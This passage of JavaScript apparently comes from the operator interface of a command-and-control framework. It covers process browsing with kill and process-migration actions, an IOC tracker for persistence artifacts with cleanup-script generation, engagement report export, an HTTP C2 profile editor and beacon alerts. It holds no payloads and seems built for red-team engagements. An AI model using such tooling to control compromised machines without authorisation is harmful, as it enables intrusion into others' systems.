    if (e === 'mmc.exe' || e === 'regedit.exe') return '⚙️';
    if (e === 'dwm.exe' || e === 'fontdrvhost.exe') return '🎨';
    if (e === 'spoolsv.exe') return '🖨️';
    if (e === 'audiodg.exe' || e.includes('audio')) return '🔊';
    if (o.includes('system') || o.includes('local service') || o.includes('network service')) return '⚙️';
    return '▪️';
  }

  async function loadProcs() {
    const container = document.getElementById(`pb-dock-${dockId}`);
    if (!container) return;
    const result = await App().ProcessBrowserList(sessionID);
    if (result.error) { toast('error', result.error); container.innerHTML = `<p style="padding:10px;color:var(--accent)">Error: ${esc(result.error)}</p>`; return; }

    const allProcs = result.processes.sort((a, b) => a.pid - b.pid);

    let html = `<div class="proc-browser">
      <div class="proc-toolbar">
        <input class="proc-search" id="proc-filter-${dockId}" type="text" placeholder="🔍 Filter processes..." />
        <button class="proc-tb-btn" id="proc-refresh-${dockId}">🔄 Refresh</button>
        <button class="proc-tb-btn danger" id="proc-kill-btn-${dockId}">☠️ Kill</button>
        <button class="proc-tb-btn" id="proc-migrate-btn-${dockId}">🎯 Migrate</button>
      </div>
      <div class="proc-col-header">
        <span></span><span>PID</span><span>PPID</span><span>Name</span><span>Owner</span><span>Arch</span>
      </div>
      <div class="proc-list" id="proc-rows-${dockId}">`;

    allProcs.forEach(p => {
      const icon = procIcon(p.executable, p.owner);
      const o = (p.owner || '').toLowerCase();
      const isSystem = o.includes('system') || o.includes('local service') || o.includes('network service');
      const isSelf = p.sessionID === sessionID && (p.executable || '').toLowerCase().includes('implant'); // heuristic
      const cls = isSystem ? 'proc-item proc-system' : (isSelf ? 'proc-item proc-highlight' : 'proc-item');
      html += `<div class="${cls}" data-pid="${p.pid}" data-search="${esc((p.executable + ' ' + (p.owner || '') + ' ' + p.pid).toLowerCase())}">
        <span class="proc-icon">${icon}</span>
        <span class="proc-pid" data-no-i18n>${p.pid}</span>
        <span class="proc-pid" data-no-i18n>${p.ppid}</span>
        <span class="proc-exe" data-no-i18n>${esc(p.executable)}</span>
        <span class="proc-owner" data-no-i18n>${esc(p.owner || '')}</span>
        <span class="proc-arch" data-no-i18n>${esc(p.arch || '')}</span>
      </div>`;
    });

    html += `</div>
      <div class="proc-status">
        <span id="proc-count-${dockId}">${allProcs.length} processes</span>
        <span id="proc-selected-${dockId}">No process selected</span>
      </div>
    </div>`;
    container.innerHTML = html;

    // Search / filter
    const filterInput = container.querySelector(`#proc-filter-${dockId}`);
    const rowsContainer = container.querySelector(`#proc-rows-${dockId}`);
    const countLabel = container.querySelector(`#proc-count-${dockId}`);
    filterInput?.addEventListener('input', () => {
      const q = filterInput.value.toLowerCase();
      let visible = 0;
      rowsContainer.querySelectorAll('.proc-item').forEach(row => {
        const match = !q || (row.dataset.search || '').includes(q);
        row.style.display = match ? '' : 'none';
        if (match) visible++;
      });
      countLabel.textContent = q ? `${visible} / ${allProcs.length} processes` : `${allProcs.length} processes`;
    });

    // Row selection
    let selectedPID = null;
    container.querySelectorAll('.proc-item').forEach(item => {
      item.addEventListener('click', () => {
        container.querySelectorAll('.proc-item').forEach(i => i.classList.remove('selected'));
        item.classList.add('selected');
        selectedPID = parseInt(item.dataset.pid);
        container.querySelector(`#proc-selected-${dockId}`).textContent = `Selected: PID ${selectedPID} — ${item.querySelector('.proc-exe')?.textContent || ''}`;
      });
    });

    // Action buttons
    container.querySelector(`#proc-refresh-${dockId}`)?.addEventListener('click', () => loadProcs());
    container.querySelector(`#proc-kill-btn-${dockId}`)?.addEventListener('click', async () => {
      if (!selectedPID) { toast('info', 'Select a process first'); return; }
      const ok = await uiConfirm(`Kill PID ${selectedPID}?`, { title: 'Kill Process', okLabel: 'Kill', danger: true });
      if (!ok) return;
      await App().ProcessBrowserKill(sessionID, selectedPID);
      toast('ok', `Killed PID ${selectedPID}`);
      loadProcs();
    });
    container.querySelector(`#proc-migrate-btn-${dockId}`)?.addEventListener('click', () => {
      if (!selectedPID) { toast('info', 'Select a process first'); return; }
      toast('info', `Migrate into PID ${selectedPID} — use 'migrate ${selectedPID} <profile>' in console`);
    });
  }
  loadProcs();
}

// ── Context Menu Handlers for File/Process Browser ───────────────────────────
document.getElementById('ctx-files')?.addEventListener('click', () => {
  if (activeCtxAgent && activeCtxAgent.kind === 'session') openFileBrowser(activeCtxAgent.obj.id);
  else if (activeCtxAgent) toast('info', 'File browser requires an interactive session (not a beacon)');
  document.getElementById('ctx-menu').classList.add('hidden');
});
document.getElementById('ctx-processes')?.addEventListener('click', () => {
  if (activeCtxAgent && activeCtxAgent.kind === 'session') openProcessBrowser(activeCtxAgent.obj.id);
  else if (activeCtxAgent) toast('info', 'Process browser requires an interactive session (not a beacon)');
  document.getElementById('ctx-menu').classList.add('hidden');
});

// ── Auto-start timer on first beacon ─────────────────────────────────────────
function onFirstAgent() {
  if (!engagementTimerInterval) startEngagementTimer();
  refreshKillChain();
}

// ── Sound on new beacon/session ──────────────────────────────────────────────
function playBeaconSound() {
  try {
    const ctx = new (window.AudioContext || window.webkitAudioContext)();
    const osc = ctx.createOscillator();
    const gain = ctx.createGain();
    osc.connect(gain);
    gain.connect(ctx.destination);
    osc.frequency.value = 800;
    osc.type = 'sine';
    gain.gain.value = 0.1;
    osc.start();
    osc.stop(ctx.currentTime + 0.15);
    setTimeout(() => {
      const osc2 = ctx.createOscillator();
      osc2.connect(gain);
      osc2.frequency.value = 1200;
      osc2.type = 'sine';
      osc2.start();
      osc2.stop(ctx.currentTime + 0.1);
    }, 180);
  } catch(e) {}
}

// ── IOC Tracker Panel ────────────────────────────────────────────────────────
async function openIOCPanel() {
  const iocs = await App().GetIOCs().catch(() => []);
  const iocTypeColor = { file:'var(--warn)', service:'var(--accent)', regkey:'var(--info)', schtask:'var(--ok)', user:'var(--cyan)', cron:'var(--muted)' };

  let html = `<div class="ioc-panel" style="display:flex;flex-direction:column;gap:0">
    <div style="display:flex;gap:8px;padding:0 0 12px 0;align-items:center;flex-wrap:wrap">
      <button id="ioc-cleanup-btn" class="btn small">Generate Cleanup Script</button>
      <button id="ioc-add-btn" class="btn small">+ Add Manual IOC</button>
      <button id="ioc-clear-btn" class="btn small">Clear All</button>
      <span class="spacer"></span>
      <span style="color:var(--muted);font-size:11px">${iocs.length} IOC(s) tracked</span>
    </div>`;

  if (iocs.length === 0) {
    html += `<div style="padding:24px 0;text-align:center;color:var(--muted);font-size:12px">
      <div style="font-size:28px;margin-bottom:8px">🔍</div>
      No IOCs tracked yet.<br>IOCs are recorded automatically when persistence/spawn scripts run.
    </div>`;
  } else {
    html += `<table class="data-table" style="font-size:11px"><thead><tr>
      <th>#</th><th>Time</th><th>Host</th><th>Type</th><th>Path</th><th>Detail</th>
    </tr></thead><tbody>`;
    iocs.forEach(i => {
      const col = iocTypeColor[i.type] || 'var(--muted)';
      html += `<tr>
        <td style="color:var(--muted);font-family:var(--mono)">${i.id}</td>
        <td style="color:var(--muted)" data-no-i18n>${i.timestamp}</td>
        <td data-no-i18n>${esc(i.host)}</td>
        <td><span style="color:${col};font-weight:700;font-size:10px;text-transform:uppercase;background:${col}18;border:1px solid ${col}40;padding:1px 6px;border-radius:3px" data-no-i18n>${i.type}</span></td>
        <td style="font-family:var(--mono);color:var(--text-dim)" data-no-i18n>${esc(i.path)}</td>
        <td style="color:var(--muted)" data-no-i18n>${esc(i.detail)}</td>
      </tr>`;
    });
    html += '</tbody></table>';
  }
  html += '<pre id="ioc-script-output" class="scr-output" style="display:none;margin-top:12px"></pre></div>';

  openViewPanel('iocs', 'IOC Tracker', html);

  document.getElementById('ioc-cleanup-btn')?.addEventListener('click', async () => {
    const script = await App().GenerateCleanupScript();
    const out = document.getElementById('ioc-script-output');
    out.style.display = 'block';
    out.textContent = script;
  });
  document.getElementById('ioc-clear-btn')?.addEventListener('click', async () => {
    const ok = await uiConfirm('Clear all tracked IOCs?', { title: 'Clear IOCs', okLabel: 'Clear', danger: true });
    if (!ok) return;
    await App().ClearIOCs();
    openIOCPanel();
  });
  document.getElementById('ioc-add-btn')?.addEventListener('click', async () => {
    const host = await uiPrompt('Host (IP or hostname):', '', { title: 'Add IOC – Host' });
    if (!host) return;
    const type = await uiPrompt('Type (file/service/regkey/schtask/user/cron):', 'file', { title: 'Add IOC – Type' });
    if (!type) return;
    const path = await uiPrompt('Path / Name:', '', { title: 'Add IOC – Path' });
    if (!path) return;
    const detail = await uiPrompt('Detail (optional):', '', { title: 'Add IOC – Detail' }) || '';
    await App().AddIOC(host, type, path, detail);
    openIOCPanel();
  });
}

// ── Export Report ────────────────────────────────────────────────────────────
async function exportReport() {
  await languageSynced();
  const report = await App().GenerateReport().catch(e => '# Error generating report\n\n' + e);
  const html = `<div style="display:flex;flex-direction:column;gap:10px;flex:1;min-height:0">
    <div style="display:flex;gap:8px;align-items:center;flex-wrap:wrap">
      <button id="report-copy-btn" class="btn small">Copy to Clipboard</button>
      <button id="report-console-btn" class="btn small">Print to Console</button>
      <span id="report-status" style="color:var(--muted);font-size:11px"></span>
    </div>
    <pre id="report-content" class="scr-output" style="flex:1;min-height:300px;overflow:auto;white-space:pre-wrap;word-break:break-word;font-size:11.5px;line-height:1.6">${esc(report)}</pre>
  </div>`;
  openViewPanel('_report', 'Engagement Report', html);

  document.getElementById('report-copy-btn')?.addEventListener('click', () => {
    navigator.clipboard.writeText(report).then(() => {
      document.getElementById('report-status').textContent = 'Copied!';
      toast('ok', 'Report copied to clipboard');
    }).catch(() => {
      const el = document.getElementById('report-content');
      const range = document.createRange(); range.selectNodeContents(el);
      const sel = window.getSelection(); sel.removeAllRanges(); sel.addRange(range);
      document.getElementById('report-status').textContent = 'Text selected — Ctrl+C to copy';
    });
  });

  document.getElementById('report-console-btn')?.addEventListener('click', () => {
    // Print the report into the active session console tab
    const panelId = activeInteractId ? `ip-${activeInteractId}` : null;
    const out = panelId ? document.querySelector(`#${panelId} .console-out`) : null;
    if (out) {
      const block = document.createElement('div');
      block.className = 'out';
      block.style.cssText = 'white-space:pre-wrap;color:var(--text-dim);font-size:11px;border-top:1px solid var(--border);padding:8px 0;margin-top:4px';
      block.textContent = report;
      out.appendChild(block);
      out.scrollTop = out.scrollHeight;
      hideModal();
      toast('ok', 'Report printed to console');
    } else {
      toast('info', 'Open a session tab first, then use Print to Console');
    }
  });
}

// ── C2 Profile Editor ─────────────────────────────────────────────────────────
async function openC2ProfileEditor(selectedName) {
  const profiles = await App().ListHTTPC2Profiles().catch(() => []);
  let profileOpts = profiles.length
    ? profiles.map(p => `<div class="c2p-item" data-name="${esc(p.name)}" data-no-i18n>${esc(p.name)}</div>`).join('')
    : '<div style="color:var(--muted);padding:10px;font-size:11px">No HTTP C2 profiles found</div>';

  const html = `<div class="c2-editor">
    <div class="c2-left">
      <div class="c2-list-header">HTTP C2 Profiles</div>
      <div class="c2-profile-list" id="c2-profile-list">${profileOpts}</div>
      <div class="c2-list-footer">
        <button class="btn small" id="c2-new-btn">+ New Profile</button>
      </div>
    </div>
    <div class="c2-right">
      <div class="c2-editor-toolbar">
        <span class="c2-editor-name" id="c2-active-name">Select a profile to edit</span>
        <span class="spacer"></span>
        <button class="btn small" id="c2-import-btn">Import JSON</button>
        <button class="btn small" id="c2-export-btn">Export JSON</button>
        <button class="btn small" id="c2-save-btn">Save (Overwrite)</button>
        <button class="btn small" id="c2-save-new-btn">Save as New</button>
      </div>
      <textarea class="c2-json-editor" id="c2-json-editor" placeholder='{ &quot;name&quot;: &quot;my-profile&quot;, ... }' spellcheck="false"></textarea>
      <div class="c2-editor-status" id="c2-editor-status"></div>
    </div>
  </div>`;

  openViewPanel('c2profiles', 'C2 Profile Editor', html);

  const editor = document.getElementById('c2-json-editor');
  const status = document.getElementById('c2-editor-status');
  const activeName = document.getElementById('c2-active-name');
  let transferring = false;

  // Load profile into editor
  async function loadProfile(name) {
    status.textContent = 'Loading...';
    const json = await App().GetHTTPC2Profile(name).catch(e => null);
    if (!json) { status.textContent = 'Failed to load profile'; return; }
    editor.value = json;
    activeName.dataset.noI18n = 'true';
    activeName.textContent = name;
    status.textContent = `Loaded: ${name}`;
    document.querySelectorAll('.c2p-item').forEach(el => el.classList.toggle('active', el.dataset.name === name));
  }

  document.querySelectorAll('.c2p-item').forEach(el => {
    el.addEventListener('click', () => loadProfile(el.dataset.name));
  });

  document.getElementById('c2-import-btn')?.addEventListener('click', async () => {
    if (transferring) return;
    const path = await App().ChooseLocalFile('Select HTTP C2 profile JSON').catch(e => { status.textContent = 'Import failed: ' + e; return ''; });
    if (!path) { status.textContent = 'Import cancelled'; return; }
    transferring = true;
    status.textContent = 'Reading profile…';
    try {
      const imported = await App().ReadHTTPC2ProfileFile(path);
      const current = await App().ListHTTPC2Profiles().catch(() => []);
      const exists = (current || []).some(profile => profile.name === imported.name);
      if (exists) {
        const replace = await uiConfirm(`Replace HTTP C2 profile ${imported.name}?`, { title: 'Replace C2 profile', okLabel: 'Replace', danger: true });
        if (!replace) { status.textContent = 'Import cancelled'; return; }
      }
      await App().SaveHTTPC2Profile(imported.profileJson, exists);
      toast('ok', exists ? `C2 profile replaced: ${imported.name}` : `C2 profile imported: ${imported.name}`);
      await openC2ProfileEditor(imported.name);
    } catch (e) {
      status.textContent = 'Import failed: ' + e;
      toast('err', String(e));
    } finally {
      transferring = false;
    }
  });

  document.getElementById('c2-export-btn')?.addEventListener('click', async () => {
    if (transferring) return;
    if (!editor.value.trim()) { status.textContent = 'Editor is empty'; return; }
    transferring = true;
    status.textContent = 'Exporting…';
    try {
      const path = await App().ExportHTTPC2Profile(editor.value);
      status.textContent = `Exported: ${path}`;
      toast('ok', `C2 profile exported: ${path}`);
    } catch (e) {
      status.textContent = 'Export failed: ' + e;
      if (!String(e).includes('cancelled')) toast('err', String(e));
    } finally {
      transferring = false;
    }
  });

  document.getElementById('c2-save-btn')?.addEventListener('click', async () => {
    const json = editor.value.trim();
    if (!json) { status.textContent = 'Editor is empty'; return; }
    status.textContent = 'Saving...';
    const err = await App().SaveHTTPC2Profile(json, true).catch(e => e.toString());
    if (err) { status.textContent = 'Error: ' + err; toast('error', err); return; }
    status.textContent = 'Saved!';
    toast('ok', 'C2 profile saved (overwrite)');
  });

  document.getElementById('c2-save-new-btn')?.addEventListener('click', async () => {
    const json = editor.value.trim();
    if (!json) { status.textContent = 'Editor is empty'; return; }
    status.textContent = 'Saving as new...';
    const err = await App().SaveHTTPC2Profile(json, false).catch(e => e.toString());
    if (err) { status.textContent = 'Error: ' + err; toast('error', err); return; }
    status.textContent = 'Saved as new profile!';
    toast('ok', 'New C2 profile created');
    openC2ProfileEditor(); // refresh list
  });

  document.getElementById('c2-new-btn')?.addEventListener('click', () => {
    editor.value = JSON.stringify({ name: 'new-profile', implantConfig: {}, serverConfig: {} }, null, 2);
    delete activeName.dataset.noI18n;
    activeName.textContent = 'New Profile';
    status.textContent = 'Edit JSON and click "Save as New"';
    document.querySelectorAll('.c2p-item').forEach(el => el.classList.remove('active'));
  });

  if (selectedName) await loadProfile(selectedName);
}

// Wire up sound & count check interval
if (typeof window !== 'undefined') {
  let lastAgentCount = 0;
  setInterval(async () => {
    try {
      const sessions = await App().ListSessions().catch(() => []);
      const beacons = await App().ListBeacons().catch(() => []);
      const total = (sessions?.length || 0) + (beacons?.length || 0);
      if (total > lastAgentCount && lastAgentCount > 0) {
        playBeaconSound();
      }
      lastAgentCount = total;
    } catch(e) {}
  }, 5000);
}

